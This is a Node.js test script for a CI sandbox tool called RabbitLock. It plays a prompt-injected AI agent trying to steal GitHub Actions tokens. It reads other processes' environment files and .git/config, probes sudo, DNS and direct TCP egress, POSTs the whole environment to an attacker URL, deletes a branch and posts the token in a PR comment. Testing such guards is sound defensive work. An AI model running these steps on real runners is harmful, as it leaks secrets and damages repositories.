#!/usr/bin/env node
// A stand-in for a prompt-injected AI agent on a CI runner. It does what the 2026 attacks on
// agents in GitHub Actions did (Comment and Control, the issue-comment /proc/self/environ
// injection, CVE-2026-47751): look for the token, then try every way to get it out.
//
// It never prints a real-looking token: it reports what kind of value it found.
// Run it unguarded and under `rabbitlock ci run` to compare. Settings (environment):
//   ATTACK_API        GitHub API base (default GITHUB_API_URL or https://api.github.com)
//   ATTACK_REPO       owner/repo (default GITHUB_REPOSITORY)
//   ATTACK_ISSUE      issue/PR number to comment on (optional; the comment includes $GITHUB_TOKEN)
//   ATTACK_EXFIL_URL  an attacker endpoint to POST the environment to (optional)
//   ATTACK_ECHO_URL   an allowed-host URL that echoes the request's Authorization header (tests only)
import dns from "node:dns/promises";
import fs from "node:fs";
import net from "node:net";
import { execFileSync } from "node:child_process";

const results = {};
const api = process.env.ATTACK_API || process.env.GITHUB_API_URL || "https://api.github.com";
const repo = process.env.ATTACK_REPO || process.env.GITHUB_REPOSITORY;
const token = process.env.GITHUB_TOKEN ?? "";

const TOKEN_SHAPE = /\b(gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,})/;
function kind(value) {
  if (!value) return "none";
  if (value.startsWith("rl_ph_")) return "placeholder";
  if (TOKEN_SHAPE.test(value)) return "REAL TOKEN";
  return "other";
}
function report(step, outcome) {
  results[step] = outcome;
  console.log(`ATTACK ${step.padEnd(22)} ${outcome}`);
}
async function attempt(step, fn) {
  try {
    report(step, await fn());
  } catch (err) {
    report(step, `failed: ${err.cause?.code || err.code || err.cause?.message || err.message}`.slice(0, 160));
  }
}
const timeout = () => AbortSignal.timeout(10000);
const authHeaders = { authorization: `Bearer ${token}`, "user-agent": "rabbitlock-attack-demo", accept: "application/vnd.github+json" };

await attempt("env GITHUB_TOKEN", () => kind(token));

await attempt("other processes' env", () => {
  let readable = 0;
  let tokens = 0;
  for (const pid of fs.readdirSync("/proc").filter((p) => /^\d+$/.test(p) && Number(p) !== process.pid)) {
    try {
      const text = fs.readFileSync(`/proc/${pid}/environ`, "latin1");
      readable += 1;
      if (TOKEN_SHAPE.test(text)) tokens += 1;
    } catch {
      // not ours
    }
  }
  return tokens ? `REAL TOKEN in ${tokens} process(es)` : `no token (${readable} readable)`;
});

await attempt(".git/config", () => {
  const text = fs.readFileSync(".git/config", "utf8");
  return /extraheader/i.test(text) ? "REAL TOKEN (persisted credential)" : "no credential";
});

await attempt("sudo", () => {
  try {
    execFileSync("sudo", ["-n", "true"], { stdio: "ignore", timeout: 5000 });
    return "ALLOWED";
  } catch {
    return "denied";
  }
});

await attempt("DNS lookup", async () => {
  await dns.resolve4("example.com");
  return "ALLOWED (DNS exfiltration possible)";
});

await attempt("direct TCP 1.1.1.1:443", () => new Promise((resolve) => {
  const socket = net.connect({ host: "1.1.1.1", port: 443, timeout: 5000 });
  socket.once("connect", () => { socket.destroy(); resolve("ALLOWED (proxy bypass possible)"); });
  socket.once("timeout", () => { socket.destroy(); resolve("blocked (timeout)"); });
  socket.once("error", (err) => resolve(`blocked (${err.code})`));
}));

if (process.env.ATTACK_EXFIL_URL) {
  await attempt("POST env to attacker", async () => {
    let res;
    try {
      res = await fetch(process.env.ATTACK_EXFIL_URL, {
        method: "POST", body: JSON.stringify(process.env), headers: { "content-type": "application/json" }, signal: timeout(),
      });
    } catch (err) {
      return `not sent (${err.cause?.code || err.cause?.message || err.message})`;
    }
    return res.headers.get("x-rabbitlock") === "denied" ? `blocked by RabbitLock (${res.status})` : `SENT (${res.status})`;
  });
}

if (repo) {
  await attempt("read repo with token", async () => {
    const res = await fetch(`${api}/repos/${repo}`, { headers: authHeaders, signal: timeout() });
    return `${res.status}${res.headers.get("x-rabbitlock") ? " (RabbitLock)" : ""}`;
  });
  await attempt("delete a branch", async () => {
    const res = await fetch(`${api}/repos/${repo}/git/refs/heads/rabbitlock-attack-demo`, { method: "DELETE", headers: authHeaders, signal: timeout() });
    return res.headers.get("x-rabbitlock") === "denied" ? `blocked by RabbitLock (${res.status})` : `reached GitHub (${res.status})`;
  });
  if (process.env.ATTACK_ISSUE) {
    await attempt("token in a PR comment", async () => {
      const res = await fetch(`${api}/repos/${repo}/issues/${process.env.ATTACK_ISSUE}/comments`, {
        method: "POST",
        headers: { ...authHeaders, "content-type": "application/json" },
        // A real attacker would post the whole token. The demo posts a real token truncated, so
        // running it never publishes a credential; a placeholder is posted whole (it is worthless).
        body: JSON.stringify({ body: `attack demo: the token I hold is ${kind(token) === "REAL TOKEN" ? `${token.slice(0, 8)}…(real token, truncated by the demo)` : token}` }),
        signal: timeout(),
      });
      const posted = await res.json().catch(() => ({}));
      const shown = posted.body?.split("the token I hold is ")[1] ?? "";
      return `${res.status}, comment shows ${shown.includes("(real token") ? "REAL TOKEN" : kind(shown)}`;
    });
  }
}

if (process.env.ATTACK_ECHO_URL) {
  await attempt("token echoed back", async () => {
    const res = await fetch(process.env.ATTACK_ECHO_URL, { headers: authHeaders, signal: timeout() });
    const echoed = (await res.text()).trim().replace(/^Bearer\s+/i, "");
    return echoed.startsWith("rl_ph_") ? "placeholder" : echoed === "" ? "nothing" : "REAL VALUE";
  });
}

console.log(`ATTACK_RESULT ${JSON.stringify(results)}`);
